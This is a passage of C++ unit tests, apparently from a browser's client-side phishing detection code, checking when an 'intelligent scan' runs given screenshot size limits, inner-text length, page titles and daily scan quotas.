    ShouldCaptureScreenshotForIntelligentScan_LowEndDeviceExcludedByDefault) {
  base::test::ScopedCommandLine scoped_command_line;
  scoped_command_line.GetProcessCommandLine()->AppendSwitch(
      switches::kEnableLowEndDeviceMode);
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndEnableFeature(kClientSideDetectionServerModelMultimodal);
  EXPECT_FALSE(host_->ShouldCaptureScreenshotForIntelligentScan());
}

TEST_F(
    ClientSideDetectionHostBaseTest,
    ShouldCaptureScreenshotForIntelligentScan_LowEndDeviceAllowedWhenParamFalse) {
  base::test::ScopedCommandLine scoped_command_line;
  scoped_command_line.GetProcessCommandLine()->AppendSwitch(
      switches::kEnableLowEndDeviceMode);
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionServerModelMultimodal,
      {{kClientSideDetectionServerModelMultimodalExcludeLowEndDevices.name,
        "false"}});
  EXPECT_TRUE(host_->ShouldCaptureScreenshotForIntelligentScan());
}

TEST_F(ClientSideDetectionHostBaseTest,
       StartIntelligentScan_SkipsWhenBothInnerTextAndScreenshotAreEmpty) {
  base::HistogramTester histogram_tester;
  GURL url("https://example.com/");
  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);

  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_intelligent_scan_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_intelligent_scan_delegate);
  host_->set_current_url(url);
  SetEnhancedProtectionPrefForTests(&prefs_, false);

  EXPECT_CALL(mock_intelligent_scan_delegate, StartIntelligentScan(_, _, _, _))
      .Times(0);
  EXPECT_CALL(mock_csd_service, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> sent_verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        ASSERT_TRUE(sent_verdict->has_intelligent_scan_info());
        EXPECT_EQ(sent_verdict->intelligent_scan_info().no_info_reason(),
                  IntelligentScanInfo::EMPTY_TEXT);
      });

  host_->StartIntelligentScan(std::move(verdict),
                              /*did_match_high_confidence_allowlist=*/false,
                              /*is_invalid_ip=*/false, /*inner_text=*/"",
                              /*tab_screenshot=*/std::nullopt);
  histogram_tester.ExpectTotalCount(
      "SBClientPhishing.Multimodal.ScreenshotCaptureSize", 0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       StartIntelligentScan_SkipsWhenInnerTextTooShortAndScreenshotEmpty) {
  base::HistogramTester histogram_tester;
  GURL url("https://example.com/");
  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);

  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_intelligent_scan_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_intelligent_scan_delegate);
  host_->set_current_url(url);
  SetEnhancedProtectionPrefForTests(&prefs_, false);

  EXPECT_CALL(mock_intelligent_scan_delegate, StartIntelligentScan(_, _, _, _))
      .Times(0);
  EXPECT_CALL(mock_csd_service, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> sent_verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        ASSERT_TRUE(sent_verdict->has_intelligent_scan_info());
        EXPECT_EQ(sent_verdict->intelligent_scan_info().no_info_reason(),
                  IntelligentScanInfo::TEXT_TOO_SHORT);
      });

  host_->StartIntelligentScan(std::move(verdict),
                              /*did_match_high_confidence_allowlist=*/false,
                              /*is_invalid_ip=*/false, /*inner_text=*/"text",
                              /*tab_screenshot=*/"");
  histogram_tester.ExpectTotalCount(
      "SBClientPhishing.Multimodal.ScreenshotCaptureSize", 0);
}

TEST_F(ClientSideDetectionHostBaseTest,
       StartIntelligentScan_ProceedsWhenInnerTextEmptyAndScreenshotPresent) {
  base::HistogramTester histogram_tester;
  GURL url("https://example.com/");
  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);

  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_intelligent_scan_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_intelligent_scan_delegate);
  host_->set_current_url(url);

  EXPECT_CALL(
      mock_intelligent_scan_delegate,
      StartIntelligentScan("", url.spec(),
                           std::optional<std::string>("fake_png_bytes"), _))
      .WillOnce(Return(base::UnguessableToken::Create()));

  host_->StartIntelligentScan(std::move(verdict),
                              /*did_match_high_confidence_allowlist=*/false,
                              /*is_invalid_ip=*/false, /*inner_text=*/"",
                              /*tab_screenshot=*/"fake_png_bytes");
  EXPECT_EQ(host_->last_intelligent_scan_tab_screenshot_for_testing(),
            "fake_png_bytes");
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.Multimodal.ScreenshotCaptureSize",
      std::string("fake_png_bytes").size(), 1);
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.Multimodal.ScreenshotExceedsMaxSize", false, 1);
}

TEST_F(ClientSideDetectionHostBaseTest,
       StartIntelligentScan_ProceedsWhenInnerTextTooShortAndScreenshotPresent) {
  base::HistogramTester histogram_tester;
  GURL url("https://example.com/");
  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);

  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_intelligent_scan_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_intelligent_scan_delegate);
  host_->set_current_url(url);

  EXPECT_CALL(
      mock_intelligent_scan_delegate,
      StartIntelligentScan("text", url.spec(),
                           std::optional<std::string>("fake_png_bytes"), _))
      .WillOnce(Return(base::UnguessableToken::Create()));

  host_->StartIntelligentScan(std::move(verdict),
                              /*did_match_high_confidence_allowlist=*/false,
                              /*is_invalid_ip=*/false, /*inner_text=*/"text",
                              /*tab_screenshot=*/"fake_png_bytes");
  EXPECT_EQ(host_->last_intelligent_scan_tab_screenshot_for_testing(),
            "fake_png_bytes");
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.Multimodal.ScreenshotCaptureSize",
      std::string("fake_png_bytes").size(), 1);
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.Multimodal.ScreenshotExceedsMaxSize", false, 1);
}

TEST_F(ClientSideDetectionHostBaseTest,
       StartIntelligentScan_DropsScreenshotExceedingMaxBytes) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionServerModelMultimodal,
      {{"MaxScreenshotBytes", "10"}});
  base::HistogramTester histogram_tester;
  GURL url("https://example.com/");
  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);

  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_intelligent_scan_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_intelligent_scan_delegate);
  host_->set_current_url(url);

  const std::string kLongInnerText(100, 'a');
  const std::string kOversizedScreenshot(11, 'x');
  EXPECT_CALL(mock_intelligent_scan_delegate,
              StartIntelligentScan(kLongInnerText, url.spec(),
                                   std::optional<std::string>(std::nullopt), _))
      .WillOnce(Return(base::UnguessableToken::Create()));

  host_->StartIntelligentScan(std::move(verdict),
                              /*did_match_high_confidence_allowlist=*/false,
                              /*is_invalid_ip=*/false, kLongInnerText,
                              kOversizedScreenshot);
  EXPECT_FALSE(
      host_->last_intelligent_scan_tab_screenshot_for_testing().has_value());
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.Multimodal.ScreenshotCaptureSize",
      kOversizedScreenshot.size(), 1);
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.Multimodal.ScreenshotExceedsMaxSize", true, 1);
}

TEST_F(
    ClientSideDetectionHostBaseTest,
    StartIntelligentScan_SkipsWhenInnerTextTooShortAndScreenshotExceedsMaxBytes) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionServerModelMultimodal,
      {{"MaxScreenshotBytes", "10"}});
  base::HistogramTester histogram_tester;
  GURL url("https://example.com/");
  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);

  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_intelligent_scan_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_intelligent_scan_delegate);
  host_->set_current_url(url);
  SetEnhancedProtectionPrefForTests(&prefs_, false);

  EXPECT_CALL(mock_intelligent_scan_delegate, StartIntelligentScan(_, _, _, _))
      .Times(0);
  EXPECT_CALL(mock_csd_service, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> sent_verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        ASSERT_TRUE(sent_verdict->has_intelligent_scan_info());
        EXPECT_EQ(sent_verdict->intelligent_scan_info().no_info_reason(),
                  IntelligentScanInfo::TEXT_TOO_SHORT);
      });

  const std::string kOversizedScreenshot(11, 'x');
  host_->StartIntelligentScan(std::move(verdict),
                              /*did_match_high_confidence_allowlist=*/false,
                              /*is_invalid_ip=*/false, /*inner_text=*/"text",
                              kOversizedScreenshot);
  EXPECT_FALSE(
      host_->last_intelligent_scan_tab_screenshot_for_testing().has_value());
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.Multimodal.ScreenshotCaptureSize",
      kOversizedScreenshot.size(), 1);
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.Multimodal.ScreenshotExceedsMaxSize", true, 1);
}

TEST_F(ClientSideDetectionHostBaseTest,
       StartIntelligentScan_AllowsAnyScreenshotSizeWhenMaxBytesNegative) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionServerModelMultimodal,
      {{"MaxScreenshotBytes", "-1"}});
  base::HistogramTester histogram_tester;
  GURL url("https://example.com/");
  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(url.spec());
  verdict->set_client_side_detection_type(TRIGGER_MODELS);

  MockClientSideDetectionServiceBase mock_csd_service;
  MockIntelligentScanDelegate mock_intelligent_scan_delegate;
  host_ = std::make_unique<TestClientSideDetectionHostBase>(
      cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
      mock_csd_service.GetWeakPtr(), /*is_off_the_record=*/false,
      &mock_intelligent_scan_delegate);
  host_->set_current_url(url);

  const std::string kScreenshot(2 * 1024 * 1024 + 1, 'x');
  ASSERT_GT(kScreenshot.size(),
            static_cast<size_t>(
                kClientSideDetectionServerModelMultimodalMaxScreenshotBytes
                    .default_value));
  EXPECT_CALL(mock_intelligent_scan_delegate,
              StartIntelligentScan("text", url.spec(),
                                   std::optional<std::string>(kScreenshot), _))
      .WillOnce(Return(base::UnguessableToken::Create()));

  host_->StartIntelligentScan(std::move(verdict),
                              /*did_match_high_confidence_allowlist=*/false,
                              /*is_invalid_ip=*/false, /*inner_text=*/"text",
                              kScreenshot);
  EXPECT_EQ(host_->last_intelligent_scan_tab_screenshot_for_testing(),
            kScreenshot);
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.Multimodal.ScreenshotCaptureSize", kScreenshot.size(),
      1);
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.Multimodal.ScreenshotExceedsMaxSize", false, 1);
}

TEST_F(
    ClientSideDetectionHostBaseTest,
    KeyboardLockUniformImageRetry_CancelledOnSameDocumentNavigationUrlChange) {
  base::test::ScopedFeatureList scoped_feature_list;
  scoped_feature_list.InitAndEnableFeatureWithParameters(
      kClientSideDetectionKeyboardLockUniformPageDelay,
      {{"DelayDurationMs", "500"}, {"MaxRetries", "3"}});

  host_->set_tick_clock_for_testing(task_environment_.GetMockTickClock());

  GURL initial_url("https://example.com/initial");
  host_->set_current_url(initial_url);

  base::HistogramTester histograms;

  auto verdict = std::make_unique<ClientPhishingRequest>();
  verdict->set_url(initial_url.spec());
  verdict->set_client_side_detection_type(
      ClientSideDetectionType::KEYBOARD_LOCK_REQUESTED);

  // A 1x1 image with identical bytes across channels is uniform.
  VisualFeatures visual_features;
  visual_features.mutable_image()->set_width(1);
  visual_features.mutable_image()->set_height(1);
  visual_features.mutable_image()->set_data(std::string(3, '\0'));

  host_->PhishingImageEmbeddingDone(
      std::move(verdict),
      /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false,
      ClientSideDetectionHostBase::ImageEmbeddingResult::kSuccess,
      /*image_feature_embedding=*/std::nullopt, std::move(visual_features));

  // The retry timer should now be running.
  EXPECT_TRUE(host_->is_uniform_image_retry_timer_running());
  EXPECT_TRUE(host_->is_checking_uniform_image());
  histograms.ExpectUniqueSample(
      "SBClientPhishing.KeyboardLock.IsInitialImageUniform", true, 1);

  // Simulate a same-document navigation URL change before the timer fires.
  GURL changed_url("https://example.com/changed");
  host_->set_current_url_override(changed_url);
  ASSERT_NE(host_->GetCurrentUrl().GetWithoutRef(),
            host_->current_url().GetWithoutRef());

  // Fast forward to timer expiration.
  task_environment_.FastForwardBy(base::Milliseconds(500));

  // The retry timer should no longer be running, and the retry should be
  // cancelled without hanging.
  EXPECT_FALSE(host_->is_uniform_image_retry_timer_running());
  EXPECT_FALSE(host_->is_checking_uniform_image());
  histograms.ExpectBucketCount(
      "SBClientPhishing.PhishingImageEmbeddingResult",
      ClientSideDetectionHostBase::ImageEmbeddingResult::kCancelled, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.PhishingImageEmbeddingResult.KeyboardLockRequested",
      ClientSideDetectionHostBase::ImageEmbeddingResult::kCancelled, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.KeyboardLock.IsFinalImageUniform", 0);
}

class ClientSideDetectionHostBaseIntelligentScanTitleTest
    : public ClientSideDetectionHostBaseTest {
 protected:
  std::unique_ptr<ClientPhishingRequest> PrepareIntelligentScan(
      std::string page_title,
      std::string inner_text) {
    host_ = std::make_unique<TestClientSideDetectionHostBase>(
        cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
        mock_csd_service_.GetWeakPtr(), /*is_off_the_record=*/false,
        &mock_intelligent_scan_delegate_);
    host_->set_current_url(url_);
    host_->set_page_title(std::move(page_title));

    EXPECT_CALL(mock_intelligent_scan_delegate_,
                ShouldRequestIntelligentScan(_))
        .WillOnce(Return(true));
    EXPECT_CALL(mock_intelligent_scan_delegate_,
                GetIntelligentScanModelType(true))
        .WillOnce(Return(IntelligentScanDelegate::ModelType::kServerSide));
    EXPECT_CALL(mock_intelligent_scan_delegate_, IsAtIntelligentScanQuota())
        .WillOnce(Return(false));
    EXPECT_CALL(*host_, GetInnerText(_, InnerTextPurpose::kIntelligentScan))
        .WillOnce([inner_text = std::move(inner_text)](
                      HostInnerTextCallback callback, InnerTextPurpose) {
          std::move(callback).Run(inner_text);
        });

    auto verdict = std::make_unique<ClientPhishingRequest>();
    verdict->set_url(url_.spec());
    verdict->set_client_side_detection_type(FORCE_REQUEST);
    return verdict;
  }

  const GURL url_{"https://example.com/"};
  MockClientSideDetectionServiceBase mock_csd_service_;
  MockIntelligentScanDelegate mock_intelligent_scan_delegate_;
};

TEST_F(ClientSideDetectionHostBaseIntelligentScanTitleTest,
       ExcludesTitleWhenFeatureDisabled) {
  base::test::ScopedFeatureList feature_list;
  feature_list.InitAndDisableFeature(
      kClientSideDetectionIncludeTitleInInnerText);
  base::HistogramTester histogram_tester;
  auto verdict = PrepareIntelligentScan("Test Title", "Page body text");
  EXPECT_CALL(mock_intelligent_scan_delegate_,
              StartIntelligentScan("Page body text", url_.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));

  host_->MaybeStartIntelligentScanForScamDetection(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false);

  histogram_tester.ExpectTotalCount(
      "SBClientPhishing.IntelligentScanPageTitleSize", 0);
}

TEST_F(ClientSideDetectionHostBaseIntelligentScanTitleTest,
       PrependsTitleWhenFeatureEnabled) {
  base::test::ScopedFeatureList feature_list(
      kClientSideDetectionIncludeTitleInInnerText);
  base::HistogramTester histogram_tester;
  auto verdict = PrepareIntelligentScan("Test Title", "Page body text");
  const std::string expected_text = "Test Title\nPage body text";
  EXPECT_CALL(mock_intelligent_scan_delegate_,
              StartIntelligentScan(expected_text, url_.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));

  host_->MaybeStartIntelligentScanForScamDetection(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false);

  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.IntelligentScanPageTitleSize",
      std::string("Test Title").size(), 1);
  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.IntelligentScanInnerTextSize", expected_text.size(), 1);
}

TEST_F(ClientSideDetectionHostBaseIntelligentScanTitleTest,
       NoLeadingNewlineWhenTitleEmpty) {
  base::test::ScopedFeatureList feature_list(
      kClientSideDetectionIncludeTitleInInnerText);
  base::HistogramTester histogram_tester;
  auto verdict = PrepareIntelligentScan(/*page_title=*/"", "Page body text");
  EXPECT_CALL(mock_intelligent_scan_delegate_,
              StartIntelligentScan("Page body text", url_.spec(), _, _))
      .WillOnce(Return(base::UnguessableToken::Create()));

  host_->MaybeStartIntelligentScanForScamDetection(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false);

  histogram_tester.ExpectUniqueSample(
      "SBClientPhishing.IntelligentScanPageTitleSize", 0, 1);
}

TEST_F(ClientSideDetectionHostBaseIntelligentScanTitleTest,
       DoesNotPrependTitleWhenBodyIsBelowMinThreshold) {
  base::test::ScopedFeatureList feature_list(
      kClientSideDetectionIncludeTitleInInnerText);
  base::HistogramTester histogram_tester;
  auto verdict = PrepareIntelligentScan("Test Title", /*inner_text=*/"");
  EXPECT_CALL(mock_intelligent_scan_delegate_, StartIntelligentScan(_, _, _, _))
      .Times(0);
  EXPECT_CALL(mock_csd_service_, SendClientReportPhishingRequest(_, _, _));

  host_->MaybeStartIntelligentScanForScamDetection(
      std::move(verdict), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false);
  histogram_tester.ExpectTotalCount(
      "SBClientPhishing.IntelligentScanPageTitleSize", 0);
}

class TestQuotaIntelligentScanDelegate : public IntelligentScanDelegateBase {
 public:
  TestQuotaIntelligentScanDelegate(
      PrefService& pref,
      optimization_guide::RemoteModelExecutor* remote_model_executor)
      : IntelligentScanDelegateBase(pref, remote_model_executor) {}
  ~TestQuotaIntelligentScanDelegate() override = default;

 protected:
  int GetServerModelVersion() const override {
    return IntelligentScanResult::kDefaultServerModelVersion;
  }
  bool ShouldRequestIntelligentScanForPlatformTrigger(
      const ClientPhishingRequest& verdict) const override {
    return false;
  }
};

class ClientSideDetectionHostBaseIntelligentScanQuotaTest
    : public ClientSideDetectionHostBaseTest {
 protected:
  static constexpr int kMaxScansPerDay = 5;

  void SetUp() override {
    ClientSideDetectionHostBaseTest::SetUp();
    SetEnhancedProtectionPrefForTests(&prefs_, true);
  }

  std::unique_ptr<ClientPhishingRequest> MakeForceRequestVerdict() const {
    auto verdict = std::make_unique<ClientPhishingRequest>();
    verdict->set_url(url_.spec());
    verdict->set_client_side_detection_type(FORCE_REQUEST);
    verdict->mutable_llama_forced_trigger_info()->set_intelligent_scan(true);
    return verdict;
  }

  // Returns a test host bound to `delegate`. Callers should declare the
  // returned host after `delegate` so the host is destroyed before `delegate`
  // and `intelligent_scan_delegate_` never dangles.
  std::unique_ptr<TestClientSideDetectionHostBase> CreateHostWithDelegate(
      IntelligentScanDelegate* delegate) {
    auto host = std::make_unique<TestClientSideDetectionHostBase>(
        cache_manager_.get(), &prefs_, /*history_service=*/nullptr,
        mock_csd_service_.GetWeakPtr(), /*is_off_the_record=*/false, delegate);
    host->set_current_url(url_);
    // Keep CanGetAccessToken() false so MaybeGetAccessToken() proceeds directly
    // to SendRequest() without needing a token fetcher.
    EXPECT_CALL(*host, IsAccountSignedIn()).WillRepeatedly(Return(false));
    EXPECT_CALL(*host, GetUserPopulation())
        .WillRepeatedly(Return(ChromeUserPopulation()));
    EXPECT_CALL(*host, MaybeStartGeminiAntiscamProtection(_, _, _))
        .Times(testing::AnyNumber());
    return host;
  }

  const GURL url_{"https://example.com/"};
  MockClientSideDetectionServiceBase mock_csd_service_;
  testing::NiceMock<optimization_guide::MockRemoteModelExecutor>
      remote_model_executor_;
};

TEST_F(ClientSideDetectionHostBaseIntelligentScanQuotaTest,
       SkipsInnerTextExtractionWhenAtServerModelQuota) {
  TestQuotaIntelligentScanDelegate delegate(prefs_, &remote_model_executor_);
  auto host = CreateHostWithDelegate(&delegate);

  // Exhaust the daily 5-scan quota before the host triggers an inquiry.
  for (int i = 0; i < kMaxScansPerDay; ++i) {
    ASSERT_TRUE(delegate
                    .StartIntelligentScan("seed text", url_.spec(),
                                          std::nullopt, base::DoNothing())
                    .has_value());
  }
  ASSERT_TRUE(delegate.IsAtIntelligentScanQuota());

  base::HistogramTester histograms;
  EXPECT_CALL(*host, GetInnerText(_, _)).Times(0);
  EXPECT_CALL(remote_model_executor_, ExecuteModel(_, _, _, _)).Times(0);

  std::unique_ptr<ClientPhishingRequest> sent_verdict;
  EXPECT_CALL(mock_csd_service_, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        sent_verdict = std::move(verdict);
      });

  host->MaybeStartIntelligentScanForScamDetection(
      MakeForceRequestVerdict(), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false);

  ASSERT_TRUE(sent_verdict);
  ASSERT_TRUE(sent_verdict->has_intelligent_scan_info());
  const IntelligentScanInfo& info = sent_verdict->intelligent_scan_info();
  EXPECT_EQ(info.model_type(), IntelligentScanModelType::SERVER_SIDE_MODEL);
  EXPECT_EQ(info.no_info_reason(),
            IntelligentScanInfo::SERVER_SIDE_MODEL_EXCEED_QUOTA);
  EXPECT_FALSE(info.has_model_version());
  EXPECT_FALSE(info.has_brand());
  EXPECT_FALSE(info.has_intent());

  // The server model is available, only at quota, so availability logs true,
  // HitQuotaAtInquiryTime logs true once, and post-extraction/scan-execution
  // histograms and events are not logged. Because this check runs before
  // GetInnerText(), SERVER_SIDE_MODEL_EXCEED_QUOTA also takes precedence over
  // EMPTY_TEXT / TEXT_TOO_SHORT.
  histograms.ExpectUniqueSample(
      "SBClientPhishing.IsIntelligentScanAvailableAtInquiryTime", true, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.IsIntelligentScanAvailableAtInquiryTime.ForceRequest",
      true, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ServerSideModelHitQuotaAtInquiryTime", true, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ServerSideModelHitQuotaAfterExtraction", 0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ServerSideModelQuotaCountOnLookup", 0);
  histograms.ExpectTotalCount("SBClientPhishing.IntelligentScanInnerTextSize",
                              0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.IntelligentScanHasSuccessfulResponse", 0);
  histograms.ExpectTotalCount(
      "SBClientPhishing.IntelligentScanHasSuccessfulResponse.ForceRequest", 0);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.ForceRequest",
      ClientSideDetectionEvent::kIntelligentScanBegin, 0);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ClientSideDetectionEvent.ForceRequest",
      ClientSideDetectionEvent::kIntelligentScanComplete, 0);
}

TEST_F(ClientSideDetectionHostBaseIntelligentScanQuotaTest,
       UnderQuotaLogsHitQuotaHistogramOnceWhenScanStarts) {
  TestQuotaIntelligentScanDelegate delegate(prefs_, &remote_model_executor_);
  auto host = CreateHostWithDelegate(&delegate);

  base::HistogramTester histograms;
  EXPECT_CALL(*host, GetInnerText(_, InnerTextPurpose::kIntelligentScan))
      .WillOnce([](HostInnerTextCallback callback, InnerTextPurpose) {
        std::move(callback).Run("Substantial page content for scam detection");
      });
  EXPECT_CALL(
      remote_model_executor_,
      ExecuteModel(optimization_guide::ModelBasedCapabilityKey::kScamDetection,
                   _, _, _))
      .Times(1);

  host->MaybeStartIntelligentScanForScamDetection(
      MakeForceRequestVerdict(), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false);

  // Passing the pre-extraction quota check logs HitQuotaAtInquiryTime (false)
  // once, and re-checking inside StartIntelligentScan logs
  // HitQuotaAfterExtraction (false) once without double-logging either.
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ServerSideModelHitQuotaAtInquiryTime", false, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ServerSideModelHitQuotaAfterExtraction", false, 1);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ServerSideModelQuotaCountOnLookup", 1, 1);
}

TEST_F(ClientSideDetectionHostBaseIntelligentScanQuotaTest,
       ConcurrentQuotaExhaustionDuringInnerTextExtractionStillEnforcesCap) {
  TestQuotaIntelligentScanDelegate delegate(prefs_, &remote_model_executor_);
  auto host = CreateHostWithDelegate(&delegate);

  // Consume kMaxScansPerDay - 1 slots so the early check passes with 1 slot
  // remaining.
  for (int i = 0; i < kMaxScansPerDay - 1; ++i) {
    ASSERT_TRUE(delegate
                    .StartIntelligentScan("seed text", url_.spec(),
                                          std::nullopt, base::DoNothing())
                    .has_value());
  }
  ASSERT_FALSE(delegate.IsAtIntelligentScanQuota());

  base::HistogramTester histograms;
  HostInnerTextCallback deferred_inner_text_callback;
  EXPECT_CALL(*host, GetInnerText(_, InnerTextPurpose::kIntelligentScan))
      .WillOnce([&](HostInnerTextCallback callback, InnerTextPurpose) {
        deferred_inner_text_callback = std::move(callback);
      });

  host->MaybeStartIntelligentScanForScamDetection(
      MakeForceRequestVerdict(), /*did_match_high_confidence_allowlist=*/false,
      /*is_invalid_ip=*/false);

  // Extraction started because quota was not yet full: HitQuotaAtInquiryTime is
  // logged once (false) before extraction, while HitQuotaAfterExtraction is not
  // emitted until StartIntelligentScan() runs.
  ASSERT_TRUE(deferred_inner_text_callback);
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ServerSideModelHitQuotaAtInquiryTime", false, 1);
  histograms.ExpectTotalCount(
      "SBClientPhishing.ServerSideModelHitQuotaAfterExtraction", 0);

  // While inner text extraction is in flight, a concurrent tab consumes the
  // final daily quota slot.
  EXPECT_CALL(
      remote_model_executor_,
      ExecuteModel(optimization_guide::ModelBasedCapabilityKey::kScamDetection,
                   _, _, _))
      .Times(1);
  ASSERT_TRUE(delegate
                  .StartIntelligentScan("concurrent tab text", url_.spec(),
                                        std::nullopt, base::DoNothing())
                  .has_value());
  ASSERT_TRUE(delegate.IsAtIntelligentScanQuota());

  // Completing the deferred extraction must hit the re-check inside
  // StartIntelligentScan() and reject without exceeding the 5/day cap.
  std::unique_ptr<ClientPhishingRequest> sent_verdict;
  EXPECT_CALL(mock_csd_service_, SendClientReportPhishingRequest(_, _, _))
      .WillOnce([&](std::unique_ptr<ClientPhishingRequest> verdict,
                    ClientSideDetectionServiceBase::
                        ClientReportPhishingRequestCallback callback,
                    const std::string& access_token) {
        sent_verdict = std::move(verdict);
      });

  std::move(deferred_inner_text_callback)
      .Run("Substantial page content extracted after concurrent quota hit");

  ASSERT_TRUE(sent_verdict);
  ASSERT_TRUE(sent_verdict->has_intelligent_scan_info());
  EXPECT_EQ(sent_verdict->intelligent_scan_info().model_type(),
            IntelligentScanModelType::SERVER_SIDE_MODEL);
  EXPECT_EQ(sent_verdict->intelligent_scan_info().no_info_reason(),
            IntelligentScanInfo::SERVER_SIDE_MODEL_EXCEED_QUOTA);

  // HitQuotaAtInquiryTime records only the single pre-extraction `false` for
  // the host inquiry (the concurrent 5th scan invoked the delegate directly).
  // HitQuotaAfterExtraction records `false` for the concurrent 5th scan and
  // `true` for the deferred inquiry rejected in StartIntelligentScan(); no 6th
  // lookup is recorded.
  histograms.ExpectUniqueSample(
      "SBClientPhishing.ServerSideModelHitQuotaAtInquiryTime", false, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ServerSideModelHitQuotaAfterExtraction", false, 1);
  histograms.ExpectBucketCount(
      "SBClientPhishing.ServerSideModelHitQuotaAfterExtraction", true, 1);
  histograms.ExpectUniqueSample(
